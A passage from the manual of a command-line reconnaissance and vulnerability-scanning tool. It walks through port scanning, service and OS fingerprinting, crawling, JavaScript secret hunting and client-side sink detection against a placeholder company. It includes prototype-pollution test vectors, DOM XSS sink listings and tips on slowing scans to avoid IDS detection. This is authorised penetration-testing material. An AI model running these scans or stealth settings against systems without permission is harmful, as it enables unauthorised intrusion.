> **ðŸ”— Handoff**: Chapter 3 (Active Recon) uses:
> - Subdomains from passive DNS â†’ port scan targets
> - IPs from infra map â†’ network scan targets
> - Technologies from app inventory â†’ targeted vuln checks
> - URLs from crawl â†’ HTTP endpoint testing
> - All in database, queried by program ID

---

## 2.16 Running Without API Keys

If you **don't have API keys**, this still works:

| Command | Works? | Notes |
|---------|--------|-------|
| `passive-dns --source crt_sh` | âœ… Full | Free, no key |
| `passive-dns --source threatcrowd` | âœ… Full | Free, no key |
| `passive-dns --source dnsdumpster` | âœ… Full | Free, no key |
| `ssl-history` | âœ… Full | Public CT logs |
| `cloud-assets` | âš ï¸ Limited | Only public bucket enum |
| `dns` | âœ… Full | Active resolution |
| `whois` | âœ… Full | Public RDAP |
| `crawl` | âœ… Full | No auth needed |
| `apis` | âœ… Full | From crawl data |

**Minimum viable passive recon (zero keys):**
```bash
enumerator intelligence passive-dns --program 1 --root examplecorp.com \
  --source crt_sh --source threatcrowd --source dnsdumpster

enumerator intelligence ssl-history --program 1 --root examplecorp.com

enumerator intelligence dns --program 1 --target examplecorp.com

enumerator intelligence crawl --program 1 --seed https://examplecorp.com
```

Still yields 100-300 subdomains and full infrastructure map.


---

# Chapter 3: Active Reconnaissance

## Phase Overview

- **When**: Day 1-2 - After passive recon (Chapter 2) complete
- **Prerequisites**: Program ID, scope rules, subdomains/IPs in database from Chapter 2
- **Time**: 30-120 minutes depending on target count
- **Deliverables**:
  - Open ports & services for all in-scope targets
  - HTTP/HTTPS endpoints with tech stack
  - Service versions for vulnerability matching
  - TLS configurations
  - All stored as `network_asset` and `http_endpoint` in database

> **ðŸ”— Handoff**: Queries assets from Chapter 2 (`intelligence targets --program 1`). Feeds Chapter 4 (web mapping) and Chapter 5 (vuln scanning).

---

## 3.1 Quick Reference Table

| Task | Command | Input Source | Output |
|------|---------|--------------|--------|
| Network recon (all assets) | `network recon` | Database assets | Ports, services, OS |
| Port scan (specific) | `network scan` | `--target` | Open ports |
| Service enum | `network services` | Database assets | Version, banner |
| OS fingerprint | `network os` | `--target` | OS guess |
| HTTP endpoints | `http endpoints` | Database assets | URLs, tech |
| Tech detection | `tech detect` | Network assets | Tech stack |
| List tech | `tech list` | Database | Per-asset tech |
| List assets | `asset list` | Database | All network assets |

---

## 3.2 Network Reconnaissance (Automated)

### Scan All In-Scope Assets

```bash
# Uses assets from Chapter 2 (program 1)
enumerator network recon --target examplecorp.com --program 1 --db scanner.db
```

**What it does:**
1. Queries database for all `domain` and `ip` assets in program 1
2. Filters by scope rules (allow/deny)
3. Runs port scan on each
4. Service enumeration on open ports
5. Stores as `network_asset` records

### Expected Output

```
[green]Network reconnaissance started for program 1[/green]
  Assets in scope: 47
  Scanning: examplecorp.com (203.0.113.10)
    Ports: 22, 80, 443, 8080, 8443
    Services: ssh, http, https, http-proxy, https-alt
  Scanning: api.examplecorp.com (203.0.113.11)
    Ports: 80, 443, 3306
    Services: http, https, mysql
  Scanning: dev.examplecorp.com (203.0.113.20)
    Ports: 22, 80, 443, 9000
    Services: ssh, http, https, sonarqube
  ...
[green]Network recon complete: 47 assets scanned, 234 open ports[/green]
```

---

## 3.3 Targeted Port Scanning

### Scan Specific Target

```bash
# Full port range (1-65535)
enumerator network scan --target api.examplecorp.com \
  --ports "1-65535" --program 1 --db scanner.db

# Top 1000 ports (faster)
enumerator network scan --target api.examplecorp.com \
  --ports "top-1000" --program 1 --db scanner.db

# Specific ports
enumerator network scan --target api.examplecorp.com \
  --ports "22,80,443,3306,5432,6379,8080,8443,9000,27017" \
  --program 1 --db scanner.db
```

### Port Specification Formats

| Format | Example | Description |
|--------|---------|-------------|
| Single | `80` | One port |
| Range | `1-1000` | Inclusive range |
| Top N | `top-100` | Most common ports |
| List | `22,80,443,8080` | Comma-separated |
| All | `1-65535` | Full scan (slow) |

### Output

```
[green]Port scan complete for api.examplecorp.com (203.0.113.11)[/green]
  Open ports: 8
  22/tcp   open  ssh         OpenSSH 8.9p1 Ubuntu 3ubuntu0.1
  80/tcp   open  http        nginx 1.24.0
  443/tcp  open  ssl/http    nginx 1.24.0
  3306/tcp open  mysql       MySQL 8.0.36
  5432/tcp open  postgresql  PostgreSQL 15.4
  6379/tcp open  redis       Redis 7.2.0
  8080/tcp open  http-proxy  nginx 1.24.0
  8443/tcp open  ssl/http    nginx 1.24.0
```

---

## 3.4 Service Enumeration

### Detailed Service Detection

```bash
enumerator network services --target examplecorp.com --program 1 --db scanner.db
```

Output:
```
[green]Service enumeration for examplecorp.com[/green]
  203.0.113.10:22
    Service: ssh
    Version: OpenSSH 8.9p1 Ubuntu 3ubuntu0.1
    Banner: SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.1
    Extensions: key-exchange, hostkeys, auth-methods
  
  203.0.113.10:80
    Service: http
    Version: nginx 1.24.0
    Headers: Server: nginx/1.24.0
    Tech: nginx, Ubuntu
  
  203.0.113.10:443
    Service: ssl/http
    Version: nginx 1.24.0
    TLS: TLSv1.2, TLSv1.3
    Cert: Let's Encrypt, valid 89 days
    Tech: nginx, Ubuntu
```

---

## 3.5 OS Fingerprinting

```bash
enumerator network os --target examplecorp.com --program 1 --db scanner.db
```

Output:
```
[green]OS fingerprint for examplecorp.com (203.0.113.10)[/green]
  Best match: Linux 5.15 - 6.1 (Ubuntu 22.04/24.04)
  Confidence: 92%
  TCP/IP stack: Linux 5.x
  Uptime: ~45 days
  Distance: 12 hops
```

---

## 3.6 HTTP Endpoint Discovery

### Discover All HTTP Endpoints

```bash
enumerator http endpoints --target examplecorp.com --program 1 --db scanner.db
```

**Sources:**
- Passive crawl URLs (Chapter 2)
- Active directory bruteforce
- JavaScript analysis (Chapter 2)
- API discovery (Chapter 2)
- Sitemap.xml, robots.txt

### Output

```
[green]HTTP endpoints discovered for examplecorp.com[/green]
  Total: 1,847 endpoints
  
  By status:
    200 OK: 1,234
    301/302 Redirect: 234
    403 Forbidden: 187
    404 Not Found: 156
    500 Error: 36
  
  By type:
    Static: 834 (JS, CSS, images, fonts)
    API: 234 (/api/*, /graphql, /rest/)
    Admin: 45 (/admin/, /dashboard/, /manage/)
    Auth: 23 (/login, /oauth/, /sso/)
    Upload: 12 (/upload, /api/files)
  
  Interesting:
    /api/v1/users (200) - Potential user enumeration
    /admin/config (403) - Admin panel
    /.git/ (403) - Git exposure attempt
    /api/v1/admin/delete (403) - Dangerous endpoint
    /actuator/health (200) - Spring Boot actuator
```

---

## 3.7 Technology Detection

### Detect Tech Stack for All Assets

```bash
enumerator tech detect --program 1 --config scanner/configs/examplecorp.yaml --db scanner.db
```

Output:
```
[green]Technology detection complete[/green]
  Assets processed: 47
  Total tech hits: 189
  
  Top technologies:
    nginx: 34 assets
    Ubuntu: 28 assets
    Let's Encrypt: 25 assets
    React: 12 assets
    Node.js: 10 assets
    PostgreSQL: 8 assets
    Redis: 6 assets
    Kubernetes: 4 assets
    Elasticsearch: 3 assets
    Grafana: 2 assets
    Prometheus: 2 assets
```

### List Technologies Per Asset

```bash
enumerator tech list --program 1 --db scanner.db
```

Output:
```
asset 1      examplecorp.com          web_server     nginx            1.24.0         high
asset 1      examplecorp.com          os             ubuntu           22.04          high
asset 1      examplecorp.com          ssl            lets_encrypt     -              high
asset 2      api.examplecorp.com      web_server     nginx            1.24.0         high
asset 2      api.examplecorp.com      backend        nodejs           20.10.0        high
asset 2      api.examplecorp.com      database       postgresql       15.4           high
asset 2      api.examplecorp.com      cache          redis            7.2.0          high
asset 3      dev.examplecorp.com      ci_cd          jenkins          2.426          high
asset 3      dev.examplecorp.com      code_quality   sonarqube        10.2           medium
...
```

---

## 3.8 Asset Inventory Management

### List All Network Assets

```bash
enumerator asset list --program 1 --db scanner.db
```

Output:
```
ID   Type       Value                      Criticality  Ports        Services
1    domain     examplecorp.com            9            22,80,443    ssh,http,https
2    domain     api.examplecorp.com        8            80,443,3306  http,https,mysql
3    domain     dev.examplecorp.com        6            22,80,443    ssh,http,https
4    ip         203.0.113.10               8            22,80,443    ssh,http,https
5    ip         203.0.113.11               7            80,443,3306  http,https,mysql
...
```

### Show Asset Details

```bash
enumerator asset show --program 1 --id 2 --db scanner.db
```

Output:
```
[bold]Asset 2[/bold]
  Type: domain
  Value: api.examplecorp.com
  Criticality: 8
  Program: 1
  Created: 2024-01-15T10:30:00Z
  Updated: 2024-01-15T14:22:00Z
  
  Network:
    IPs: 203.0.113.11
    Ports: 80, 443, 3306, 5432, 6379
    Services: http, https, mysql, postgresql, redis
  
  Technologies:
    nginx 1.24.0 (web_server, high)
    Node.js 20.10.0 (backend, high)
    PostgreSQL 15.4 (database, high)
    Redis 7.2.0 (cache, high)
    Ubuntu 22.04 (os, high)
  
  HTTP Endpoints: 234
  Vulnerabilities: 0 (not scanned yet)
```

---

## 3.9 SSL/TLS Deep Analysis

### Comprehensive TLS Check

```bash
enumerator network tls --target examplecorp.com --program 1 --db scanner.db
```

Output:
```
[green]TLS analysis for examplecorp.com:443[/green]
  Certificate:
    Subject: CN=examplecorp.com
    Issuer: Let's Encrypt (R3)
    Valid: 2024-01-15 to 2024-04-14 (89 days)
    SANs: examplecorp.com, www.examplecorp.com, api.examplecorp.com
    Key: RSA 2048
    Signature: SHA256
  
  Protocols:
    TLSv1.0: Disabled âœ“
    TLSv1.1: Disabled âœ“
    TLSv1.2: Enabled âœ“
    TLSv1.3: Enabled âœ“
  
  Cipher Suites (TLSv1.3):
    TLS_AES_256_GCM_SHA384
    TLS_CHACHA20_POLY1305_SHA256
    TLS_AES_128_GCM_SHA256
  
  Cipher Suites (TLSv1.2):
    ECDHE-RSA-AES256-GCM-SHA384
    ECDHE-RSA-AES128-GCM-SHA256
    ECDHE-RSA-CHACHA20-POLY1305
  
  Security:
    HSTS: Enabled (max-age=31536000, includeSubDomains) âœ“
    HPKP: Not present
    Certificate Transparency: Yes (3 logs)
    OCSP Stapling: Yes
  
  Vulnerabilities:
    None detected
```

---

## 3.10 Active Recon Workflow Script

### Complete Active Recon Script

```bash
#!/bin/bash
# active_recon.sh - Full active reconnaissance

PROGRAM=1
CONFIG=scanner/configs/examplecorp.yaml
DB=scanner.db

echo "[+] Network reconnaissance (all assets)..."
enumerator network recon --target examplecorp.com --program $PROGRAM --db $DB

echo "[+] HTTP endpoint discovery..."
enumerator http endpoints --target examplecorp.com --program $PROGRAM --db $DB

echo "[+] Technology detection..."
enumerator tech detect --program $PROGRAM --config $CONFIG --db $DB

echo "[+] TLS analysis..."
enumerator network tls --target examplecorp.com --program $PROGRAM --db $DB

echo "[+] Asset summary..."
enumerator asset list --program $PROGRAM --db $DB

echo "[+] Tech summary..."
enumerator tech list --program $PROGRAM --db $DB
```

---

## 3.11 Rate Limiting & Performance

### Configure Scan Speed

```yaml
# In config.yaml
settings:
  speed: normal          # fast | normal | deep
  concurrency: 50        # Global concurrent operations
  rate_limit_global: 20.0   # Req/sec globally
  rate_limit_per_host: 5.0  # Req/sec per host
  timeout: 30               # HTTP timeout
```

### Speed Profiles

| Profile | Concurrency | Global Rate | Per-Host Rate | Use Case |
|---------|-------------|-------------|---------------|----------|
| `fast` | 100 | 50/s | 10/s | Quick recon, authorized wide scope |
| `normal` | 50 | 20/s | 5/s | **Default** - balanced |
| `deep` | 20 | 5/s | 1/s | Stealth, sensitive targets |

### Override Per-Command

```bash
# Faster scan for specific target
enumerator network scan --target api.examplecorp.com \
  --ports "top-1000" --program 1 --db scanner.db \
  --config <(cat scanner/configs/examplecorp.yaml | sed 's/speed: normal/speed: fast/')
```

---

## 3.12 Pro Tips & Gotchas

> **âš¡ Pro Tip**: Run `network recon` **once** at engagement start. It auto-discovers all assets from passive recon and scans them.

> **âš¡ Pro Tip**: Use `asset list --program 1` to get target list for Chapter 5 vuln scanning. Feed IDs directly.

> **âš¡ Pro Tip**: `tech detect` runs **passive fingerprinting** on stored HTTP responses. No new requests sent.

> **âš ï¸ Gotcha**: Port scanning **triggers IDS/IPS**. Use `speed: deep` and `--ports "top-100"` for stealth.

> **âš ï¸ Gotcha**: `network os` fingerprinting **requires open ports**. Closed/filtered ports = no OS guess.

> **âš ï¸ Gotcha**: HTTP endpoint discovery **respects scope rules**. Out-of-scope subdomains skipped automatically.

> **âš ï¸ Gotcha**: TLS analysis only runs on **port 443** by default. For non-standard HTTPS ports, specify explicitly.

> **ðŸ”— Handoff**: Chapter 4 (Web Mapping) consumes:
> - HTTP endpoints (1,847+) â†’ deep crawling
> - Tech stack (nginx, React, Node.js) â†’ targeted vuln checks
> - Asset criticality scores â†’ scan prioritization
> - TLS configs â†’ cert-related vuln checks

---

## 3.13 Running Without Passive Recon Data

If you **skipped Chapter 2**, you can still run active recon:

```bash
# Single target (no database assets needed)
enumerator network scan --target examplecorp.com --ports "top-1000"
enumerator http endpoints --target examplecorp.com
enumerator tech detect --program 1 --config scanner/config.yaml
enumerator network tls --target examplecorp.com

# Creates temporary program if --program omitted
```

But you **lose**:
- Auto-scoping (must manually specify targets)
- Historical comparison (Chapter 2 diff)
- Asset criticality scoring
- Tech correlation across assets


---

# Chapter 4: Web Application Mapping

## Phase Overview

- **When**: Day 2-3 - After active recon (Chapter 3) identifies HTTP endpoints
- **Prerequisites**: HTTP endpoints in database, tech stack known, auth profiles for logged-in areas
- **Time**: 60-180 minutes (crawling is the bottleneck)
- **Deliverables**:
  - Complete URL map (1000s of URLs)
  - JavaScript file inventory with analysis
  - API endpoint catalog (REST, GraphQL, gRPC)
  - Client-side attack surface (forms, inputs, storage)
  - Authentication boundaries mapped
  - All stored for Chapter 5-7 vuln testing

> **ðŸ”— Handoff**: Consumes HTTP endpoints from Chapter 3. Feeds Chapter 5 (vuln scanning), Chapter 6 (client-side), Chapter 7 (business logic), Chapter 8 (browser automation).

---

## 4.1 Quick Reference Table

| Task | Command | Input | Output |
|------|---------|-------|--------|
| Web crawl | `intelligence crawl` | Seed URL | URLs, endpoints, JS files |
| JS analysis | `js analyze` | JS files | Endpoints, secrets, frameworks |
| JS endpoints | `js endpoints` | JS files | API endpoints from JS |
| JS secrets | `js secrets` | JS files | API keys, tokens, credentials |
| API discovery | `intelligence apis` | Crawl + JS | REST/GraphQL endpoints |
| Import OpenAPI | `intelligence apis --openapi` | Spec file | API endpoints |
| CSP analysis | `clientside csp` | Target URL | CSP policy breakdown |
| Prototype pollution | `clientside prototype-pollution` | Target URL | PP sinks |
| DOM XSS | `clientside dom-xss` | Target URL | XSS sinks |
| PostMessage | `clientside postmessage` | Target URL | Message handlers |
| Template injection | `clientside template-injection` | Target URL | Template engines |
| Storage analysis | `clientside storage` | Target URL | LocalStorage, IndexedDB |
| Service Worker | `clientside sw` | Target URL | SW registrations |
| WASM analysis | `clientside wasm` | Target URL | WASM modules |
| Workers | `clientside workers` | Target URL | Web Workers |

---

## 4.2 Web Crawling

### Basic Crawl

```bash
enumerator intelligence crawl --program 1 \
  --seed https://examplecorp.com \
  --max-pages 500 \
  --db scanner.db
```

Output:
```
[green]Crawl complete: pages=234 endpoints=1,847 js=89[/green]
```

### Crawl Authenticated Areas

```bash
# Uses auth profile from Chapter 1
enumerator intelligence crawl --program 1 \
  --seed https://app.examplecorp.com/dashboard \
  --max-pages 1000 \
  --db scanner.db
```

**Requires:** Valid auth profile (cookies, tokens) configured for program.

### Crawl Configuration

```yaml
# In config.yaml
settings:
  crawl:
    max_depth: 5              # Link depth
    follow_redirects: true
    respect_robots_txt: false # Set true for polite crawling
    user_agent: "Enumerator/1.0"
    timeout: 30
    max_pages: 1000
    exclude_patterns:
      - ".*\\.pdf$"
      - ".*\\.zip$"
      - "/logout"
      - "/api/health"
```

### What Gets Stored

| Asset Type | Description | Used By |
|------------|-------------|---------|
| `url` | Discovered URLs | Vuln scanning, API discovery |
| `js_file` | JavaScript files | JS analysis, secret hunting |
| `api_endpoint` | API endpoints from HTML/JS | API testing, vuln scanning |
| `form` | HTML forms with inputs | Business logic, client-side |
| `parameter` | URL params, form fields | Parameter analysis, injection |
| `auth_boundary` | Login pages, protected routes | Auth testing |

---

## 4.3 JavaScript Analysis

### Analyze All JS Files

```bash
enumerator js analyze --program 1 --db scanner.db
```

Output:
```
[green]JavaScript analysis complete[/green]
  Files analyzed: 89
  Total endpoints extracted: 1,247
  Secrets found: 3
  Frameworks detected: React, Vue, jQuery, Lodash
```

### Extract API Endpoints from JS

```bash
enumerator js endpoints --program 1 --db scanner.db
```

Output:
```
[green]API endpoints from JavaScript[/green]
  /api/v1/users                 (fetch, GET)
  /api/v1/users/{id}            (fetch, GET)
  /api/v1/users                 (axios, POST)
  /api/v1/auth/login            (fetch, POST)
  /api/v1/auth/refresh          (axios, POST)
  /api/v1/admin/dashboard       (fetch, GET)
  /api/v1/files/upload          (axios, POST)
  /graphql                      (fetch, POST)
  /api/v1/webhooks/stripe       (axios, POST)
  ws://api.examplecorp.com/ws   (WebSocket)
  ...
```

### Find Secrets in JavaScript

```bash
enumerator js secrets --program 1 --db scanner.db
```

Output:
```
[green]Secrets found in JavaScript[/green]
  File: /static/js/main.a1b2c3d4.js
    Type: AWS Access Key
    Match: AKIAIOSFODNN7EXAMPLE
    Context: const AWS_KEY = "AKIAIOSFODNN7EXAMPLE";
  
  File: /static/js/vendor.b5c6d7e8.js
    Type: JWT Token
    Match: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
    Context: localStorage.setItem('token', 'eyJhbGc...');
  
  File: /static/js/config.f9e8d7c6.js
    Type: API Key
    Match: sk_live_51H... (Stripe)
    Context: stripeKey: "sk_live_51H..."
```

> **âš¡ Pro Tip**: Run `js secrets` **every engagement**. Devs constantly leak keys in build artifacts.

---

## 4.4 API Discovery & Cataloging

### Discover APIs from Crawl + JS

```bash
enumerator intelligence apis --program 1 --db scanner.db
```

Output:
```
[green]API discovery: {"endpoints": 47, "openapi_paths": 0, "graphql": 1}[/green]
```

### Import OpenAPI/Swagger Specification

```bash
# From file
enumerator intelligence apis --program 1 \
  --openapi api-spec.json \
  --db scanner.db

# From URL (downloads and imports)
enumerator intelligence apis --program 1 \
  --openapi https://api.examplecorp.com/openapi.json \
  --db scanner.db
```

Output:
```
[green]API discovery: {"endpoints": 234, "openapi_paths": 234, "graphql": 1}[/green]
```

### List Discovered APIs

```bash
# All API endpoints stored in database
enumerator api list --program 1 --db scanner.db
```

Output:
```
ID   Method   Path                          Source        Auth    Params
1    GET      /api/v1/users                 openapi       Bearer  query:page,limit
2    GET      /api/v1/users/{id}            openapi       Bearer  path:id
3    POST     /api/v1/users                 openapi       Bearer  body:UserCreate
4    POST     /api/v1/auth/login            openapi       None    body:LoginRequest
5    POST     /api/v1/auth/refresh          openapi       Bearer  header:Authorization
6    GET      /api/v1/admin/dashboard       js            Bearer  query:date_range
7    POST     /api/v1/files/upload          js            Bearer  form:file
8    POST     /graphql                      openapi       Bearer  body:GraphQLQuery
```

---

## 4.5 Client-Side Attack Surface Mapping

### Content Security Policy Analysis

```bash
enumerator clientside csp --target https://app.examplecorp.com --program 1 --db scanner.db
```

Output:
```
[green]CSP Analysis for https://app.examplecorp.com[/green]
  Policy: default-src 'self'; script-src 'self' 'unsafe-inline' https://cdn.examplecorp.com; style-src 'self' 'unsafe-inline'; img-src 'self' data: https:; font-src 'self' https://fonts.gstatic.com; connect-src 'self' https://api.examplecorp.com wss://api.examplecorp.com; frame-ancestors 'none'; base-uri 'self'; form-action 'self'
  
  Issues:
    [red]HIGH[/red] script-src allows 'unsafe-inline' - XSS risk
    [yellow]MEDIUM[/yellow] connect-src allows wss:// - WebSocket to api
    [green]GOOD[/green] frame-ancestors 'none' - Clickjacking protection
    [green]GOOD[/green] base-uri 'self' - Base tag injection prevented
    [green]GOOD[/green] form-action 'self' - Form hijacking prevented
  
  Score: 65/100 (Needs improvement)
```

### Prototype Pollution Detection

```bash
enumerator clientside prototype-pollution --target https://app.examplecorp.com --program 1 --db scanner.db
```

Output:
```
[green]Prototype Pollution Analysis[/green]
  Sinks found: 12
  
  High Confidence:
    Object.assign({}, userInput)                    - /static/js/main.js:234
    $.extend(true, {}, userInput)                   - /static/js/vendor.js:145
    merge(defaultConfig, userConfig)                - /static/js/config.js:67
  
  Medium Confidence:
    Object.keys(userInput).forEach(...)             - /static/js/utils.js:89
    for (key in userInput) { obj[key] = userInput[key] } - /static/js/legacy.js:23
  
  Test Vectors:
    ?__proto__[polluted]=1
    ?constructor[prototype][polluted]=1
    ?__proto__.polluted=1
```

### DOM-Based XSS Sinks

```bash
enumerator clientside dom-xss --target https://app.examplecorp.com --program 1 --db scanner.db
```

Output:
```
[green]DOM XSS Analysis[/green]
  Sinks found: 47
  
  Critical (Direct execution):
    element.innerHTML = userInput                   - /app/dashboard:156
    document.write(userInput)                       - /static/js/legacy.js:12
    eval(userInput)                                 - /static/js/analytics.js:45
    new Function(userInput)                         - /static/js/dynamic.js:78
  
  High (jQuery/Framework):
    $(selector).html(userInput)                     - 12 occurrences
    $(selector).append(userInput)                   - 8 occurrences
    element.outerHTML = userInput                   - 3 occurrences
  
  Medium (Attribute/Property):
    element.src = userInput                         - 5 occurrences
    element.href = userInput                        - 3 occurrences
    element.setAttribute('data-x', userInput)       - 7 occurrences
  
  Sources tracked:
    location.hash, location.search, document.referrer,
    window.name, localStorage, sessionStorage,
    postMessage.data, URLSearchParams
```

### PostMessage Handlers

```bash
enumerator clientside postmessage --target https://app.examplecorp.com --program 1 --db scanner.db
```

Output:
```
[green]PostMessage Handlers[/green]
  Handlers found: 3
  
  Handler 1: /app/dashboard (line 234)
    Origin check: event.origin === "https://app.examplecorp.com" âœ“
    Data validation: JSON.parse with schema âœ“
    Actions: updateUI, navigate, fetchData
  
  Handler 2: /static/js/iframe-communicator.js (line 45)
    Origin check: MISSING âœ—
    Data validation: None âœ—
    Actions: eval, postMessage, DOM manipulation
    [red]HIGH RISK[/red] - No origin validation
  
  Handler 3: /embed/widget (line 12)
    Origin check: event.origin.startsWith("https://") âš 
    Data validation: Basic type check
    Actions: resize, scroll, notifyParent
```

### Client-Side Template Injection

```bash
enumerator clientside template-injection --target https://app.examplecorp.com --program 1 --db scanner.db
```

Output:
```
[green]Template Injection Analysis[/green]
  Engines detected: Handlebars, Vue.js, AngularJS
  
  Handlebars (23 templates):
    User input in: {{user.name}}, {{user.bio}}, {{comment.text}}
    Safe: HTML-escaped by default âœ“
    Unsafe: {{{user.bio}}} (triple-stash) - 2 occurrences
  
  Vue.js (156 components):
    v-html usage: 3 (user-controlled)
    {{ }} interpolation: Auto-escaped âœ“
  
  AngularJS (legacy, 12 templates):
    ng-bind-html: 4 (requires $sce.trustAsHtml)
    [yellow]WARNING[/yellow] AngularJS sandbox bypasses known
```

### Web Storage Analysis

```bash
enumerator clientside storage --target https://app.examplecorp.com --program 1 --db scanner.db
```

Output:
```
[green]Web Storage Analysis[/green]
  LocalStorage (12 keys):
    auth_token: JWT (exp 2024-02-15) - [yellow]SENSITIVE[/yellow]
    user_prefs: JSON (theme, lang, notifications)
    cart: JSON (items, total) - [yellow]PII[/yellow]
    analytics_consent: boolean
    feature_flags: JSON (beta features)
  
  SessionStorage (5 keys):
    csrf_token: string - [green]GOOD[/green]
    form_draft: JSON (unsaved form data)
    tab_id: string
  
  IndexedDB (2 databases):
    offline_cache: 45MB (service worker)
    user_documents: 12MB (encrypted client-side)
  
  Cookies (8):
    session_id: HttpOnly, Secure, SameSite=Lax âœ“
    _ga, _gid: Analytics
    feature_flag_v2: No Secure flag âš 
```

### Service Worker Security

```bash
enumerator clientside sw --target https://app.examplecorp.com --program 1 --db scanner.db
```

Output:
```
[green]Service Worker Analysis[/green]
  Registrations: 2
  
  SW 1: /sw.js (scope: /)
    Version: v2.4.1
    Cache strategies: NetworkFirst (API), CacheFirst (static)
    Permissions: push, background-sync
    [yellow]ISSUE[/yellow] No update check interval - stale SW risk
    [green]GOOD[/green] Cache-Control headers respected
  
  SW 2: /admin/sw.js (scope: /admin/)
    Version: v1.0.0
    Cache strategies: StaleWhileRevalidate
    [red]HIGH[/red] Admin scope SW - privileged access risk
    [yellow]ISSUE[/yellow] No navigation preload
```

### WebAssembly Module Analysis

```bash
enumerator clientside wasm --target https://app.examplecorp.com --program 1 --db scanner.db
```

Output:
```
[green]WebAssembly Analysis[/green]
  Modules: 3
  
  Module 1: /static/wasm/crypto.wasm (245KB)
    Exports: encrypt, decrypt, sign, verify
    Imports: Math.random, crypto.getRandomValues
    [green]GOOD[/green] No dangerous imports (no eval, no DOM)
  
  Module 2: /static/wasm/image-processor.wasm (1.2MB)
    Exports: resize, filter, detect_faces
    Imports: WebGL, canvas
    [yellow]INFO[/yellow] Large module - verify integrity
  
  Module 3: /static/wasm/legacy-polyfill.wasm (89KB)
    Exports: polyfill_array, polyfill_object
    [red]HIGH[/red] Modifies global prototypes - prototype pollution risk
```

### Web Workers

```bash
enumerator clientside workers --target https://app.examplecorp.com --program 1 --db scanner.db
```

Output:
```
[green]Web Workers Analysis[/green]
  Workers: 4
  
  Worker 1: /static/js/worker-search.js
    Type: Dedicated
    Imports: none
    Messages: search, index, cancel
    [green]GOOD[/green] No eval, no dynamic imports
  
  Worker 2: /static/js/worker-analytics.js
    Type: Dedicated
    Imports: /static/js/vendor.js
    Messages: track, batch, flush
    [yellow]INFO[/yellow] Sends to third-party analytics
  
  Worker 3: /static/js/worker-crypto.js
    Type: Dedicated
    Imports: /static/wasm/crypto.wasm
    Messages: encrypt, decrypt, keygen
    [green]GOOD[/green] Crypto operations offloaded
  
  Worker 4: /static/js/worker-sync.js
    Type: Shared
    Messages: sync, conflict, resolve
    [yellow]INFO[/yellow] SharedWorker - cross-tab communication
```

---

## 4.6 Authentication Boundary Mapping

### Identify Auth Boundaries

```bash
# From crawl data - finds login pages, protected routes
enumerator intelligence targets --program 1 --type auth_boundary --db scanner.db
```

Output:
```
  9 auth_boundary  https://app.examplecorp.com/login
  8 auth_boundary  https://app.examplecorp.com/oauth/authorize
  7 auth_boundary  https://api.examplecorp.com/auth/token
  6 auth_boundary  https://sso.examplecorp.com/saml/acs
  5 auth_boundary  https://admin.examplecorp.com/login
```

### Test Auth Boundaries

```bash
# Check which endpoints require auth
enumerator http endpoints --target https://app.examplecorp.com --program 1 --db scanner.db \
  | grep -E "(401|403|302.*login)"
```

---

## 4.7 Complete Web Mapping Workflow

```bash
#!/bin/bash
# web_mapping.sh - Complete web application mapping

PROGRAM=1
DB=scanner.db
TARGET=https://app.examplecorp.com

echo "[+] Web crawl (authenticated)..."
enumerator intelligence crawl --program $PROGRAM --seed $TARGET --max-pages 2000 --db $DB

echo "[+] JavaScript analysis..."
enumerator js analyze --program $PROGRAM --db $DB
enumerator js endpoints --program $PROGRAM --db $DB
enumerator js secrets --program $PROGRAM --db $DB

echo "[+] API discovery..."
enumerator intelligence apis --program $PROGRAM --db $DB

echo "[+] Client-side attack surface..."
enumerator clientside csp --target $TARGET --program $PROGRAM --db $DB
enumerator clientside prototype-pollution --target $TARGET --program $PROGRAM --db $DB
enumerator clientside dom-xss --target $TARGET --program $PROGRAM --db $DB
enumerator clientside postmessage --target $TARGET --program $PROGRAM --db $DB
enumerator clientside template-injection --target $TARGET --program $PROGRAM --db $DB
enumerator clientside storage --target $TARGET --program $PROGRAM --db $DB
enumerator clientside sw --target $TARGET --program $PROGRAM --db $DB
enumerator clientside wasm --target $TARGET --program $PROGRAM --db $DB
enumerator clientside workers --target $TARGET --program $PROGRAM --db $DB

echo "[+] Summary..."
enumerator intelligence targets --program $PROGRAM --db $DB | grep -E "(url|js_file|api_endpoint|form|parameter)"
```

---

## 4.8 Pro Tips & Gotchas

> **âš¡ Pro Tip**: Run `js secrets` **before** `js analyze` - secrets often in minified vendor bundles.

> **âš¡ Pro Tip**: CSP analysis **requires** the target to send CSP header. If missing, that's a finding itself.

> **âš¡ Pro Tip**: `clientside dom-xss` traces **sources to sinks**. Review the data flow, not just sink count.

> **âš ï¸ Gotcha**: Crawl **respects scope rules**. Subdomains in `--exclude` won't be crawled.

> **âš ï¸ Gotcha**: Authenticated crawl **needs valid auth profile**. Expired tokens = 401 loops.

> **âš ï¸ Gotcha**: `js endpoints` finds **relative URLs**. Must resolve against base URL for testing.

> **âš ï¸ Gotcha**: PostMessage handlers **need origin validation**. Missing = HIGH risk.

> **âš ï¸ Gotcha**: Service Workers **persist after engagement**. Clear browser data between tests.

> **ðŸ”— Handoff**: Chapter 5 (Vuln Scanning) consumes:
> - All API endpoints â†’ targeted vuln checks
> - JS endpoints â†’ parameter analysis
> - Forms/inputs â†’ injection testing
> - Auth boundaries â†’ authz testing
> - CSP config â†’ CSP bypass attempts
> - Storage data â†’ sensitive data exposure checks


---

# Chapter 5: Vulnerability Scanning

## Phase Overview

- **When**: Day 3-5 - After web mapping (Chapter 4) complete
- **Prerequisites**: Assets, endpoints, APIs, tech stack in database; auth profiles for authenticated scanning
- **Time**: 2-8 hours (depends on scope, auth depth)
- **Deliverables**:
  - Validated findings across 35 check categories
  - Each finding with evidence, CVSS, CWE, remediation
  - Workflow state: new â†’ triaged â†’ confirmed â†’ reported
  - Executive summary + technical details per finding

> **ðŸ”— Handoff**: Consumes all prior chapters' data. Feeds Chapter 11 (intel correlation), Chapter 12 (finding management), Chapter 13 (automation).

---

## 5.1 Security Checks V2 - Complete Category List

All 35 categories (run individually or `all`):

| Category | Command | Focus |
|----------|---------|-------|
| `auth` | `security auth` | Authentication bypass, weak creds, MFA |
| `authz` | `security authz` | Authorization flaws, RBAC, ABAC |
| `misconfig` | `security misconfig` | Security misconfigurations |
| `misconfig-lifecycle` | `security misconfig-lifecycle` | Config drift, defaults |
| `disclosure` | `security disclosure` | Info disclosure, debug endpoints |
| `headers` | `security headers` | Security headers (HSTS, CSP, etc.) |
| `tls` | `security tls` | TLS config, cert issues |
